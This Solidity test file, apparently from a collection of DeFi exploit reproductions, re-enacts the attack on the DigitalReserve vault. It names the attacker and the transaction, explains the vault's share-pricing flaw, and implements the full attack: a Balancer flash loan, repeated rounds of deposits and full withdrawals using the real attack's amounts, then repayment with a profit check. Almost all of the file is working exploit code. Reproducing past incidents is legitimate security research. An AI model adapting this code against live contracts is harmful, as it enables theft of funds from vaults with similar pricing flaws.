// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~690 USD over 8 attack transactions; 0.106893 ETH (~175 USD) in this one, attacker profit 0.067392 WETH
// Attacker : https://etherscan.io/address/0x288d07e8f1ae3af002b8addaff9c6ed186f233ed
// Attack Contract : https://etherscan.io/address/0x69267601c41fff66f3d42e5316c359cc5661164f
// Vulnerable Contract : https://etherscan.io/address/0x6fb60915a541919f497a7db044541919ec92dfbe (DigitalReserve vault, DR-POD)
// Vulnerable Contract Code : https://etherscan.io/address/0x6fb60915a541919f497a7db044541919ec92dfbe#code
// Attack Tx : https://etherscan.io/tx/0x60c19321e03fce625f40e839394fafba43e7000bff9e7dfc78fb8c27cf05e03d (block 26749125)

// @Analysis
// depositDrc prices a share at what selling the WHOLE vault on Uniswap V2 would fetch in one trade. A withdrawal sells only
// the requested slice, which gets a better average price. The gap widens as the vault holds more of the illiquid MPH.
// 1. Flash loan 7 WETH from Balancer.
// 2. Buy DRC and deposit it in ten parts. Each deposit makes the vault buy FARM and MPH.
// 3. Withdraw 100% of the shares: the slice is sold for more than the deposits were credited for.
// 4. Repeat four times with the DRC that came back, sell the DRC, repay the loan.
// The DRC amounts are those of the attack transaction.

interface IDrcERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IDrcRouter {
    function swapTokensForExactTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256) external returns (uint256[] memory);
}

interface IDrcVault {
    function depositDrc(uint256, uint32) external;
    function withdrawPercentage(uint8, uint32) external;
}

interface IDrcBalancer {
    function flashLoan(address, address[] calldata, uint256[] calldata, bytes calldata) external;
}

contract DigitalReserve_exp is BaseTestWithBalanceLog {
    IDrcERC20 constant WETH = IDrcERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IDrcERC20 constant DRC = IDrcERC20(0xa150Db9b1Fa65b44799d4dD949D922c0a33Ee606);
    IDrcRouter constant ROUTER = IDrcRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    IDrcVault constant VAULT = IDrcVault(0x6fB60915a541919F497a7DB044541919EC92DFBE);
    IDrcBalancer constant BALANCER = IDrcBalancer(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    function setUp() public {
        vm.createSelectFork("mainnet", 26_749_124);
        fundingToken = address(WETH);
        vm.label(address(VAULT), "DigitalReserve");
    }

    function testExploit() public balanceLog {
        uint256 before = WETH.balanceOf(address(this));
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 7 ether;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
        assertEq(WETH.balanceOf(address(this)) - before, 67_391_863_727_292_321);
    }

    function receiveFlashLoan(address[] calldata, uint256[] calldata amounts, uint256[] calldata, bytes calldata) external {
        require(msg.sender == address(BALANCER), "not vault");
        WETH.approve(address(ROUTER), type(uint256).max);
        DRC.approve(address(VAULT), type(uint256).max);
        DRC.approve(address(ROUTER), type(uint256).max);

        // round 1: buy DRC and deposit it, ten times; each deposit makes the vault buy FARM and MPH
        uint32[10] memory first =
            [uint32(1533431), 1575417, 1618546, 1662848, 1688811, 1734492, 1781401, 1829571, 1879033, 1926827];
        for (uint256 i; i < first.length; i++) {
            ROUTER.swapTokensForExactTokens(first[i], type(uint256).max, _path(address(WETH), address(DRC)), address(this), block.timestamp);
            VAULT.depositDrc(first[i], type(uint32).max);
        }
        VAULT.withdrawPercentage(100, type(uint32).max);

        // rounds 2 to 5: redeposit the DRC that came back
        uint32[6] memory r2 = [uint32(1537188), 1594465, 1654396, 1717139, 1782865, 1742824];
        uint32[6] memory r3 = [uint32(1577897), 1637127, 1699132, 1764079, 1829826, 1699722];
        uint32[6] memory r4 = [uint32(1588087), 1647826, 1710372, 1775894, 1827855, 1885938];
        uint32[7] memory r5 = [uint32(1584178), 1643751, 1706121, 1771458, 1823187, 1888776, 266136];
        _round(r2);
        _round(r3);
        _round(r4);
        for (uint256 i; i < r5.length; i++) VAULT.depositDrc(r5[i], type(uint32).max);
        VAULT.withdrawPercentage(100, type(uint32).max);

        ROUTER.swapExactTokensForTokens(DRC.balanceOf(address(this)), 0, _path(address(DRC), address(WETH)), address(this), block.timestamp);
        WETH.transfer(address(BALANCER), amounts[0]);
    }

    function _round(uint32[6] memory drc) internal {
        for (uint256 i; i < drc.length; i++) VAULT.depositDrc(drc[i], type(uint32).max);
        VAULT.withdrawPercentage(100, type(uint32).max);
    }

    function _path(address a, address b) internal pure returns (address[] memory p) {
        p = new address[](2);
        p[0] = a;
        p[1] = b;
    }
}
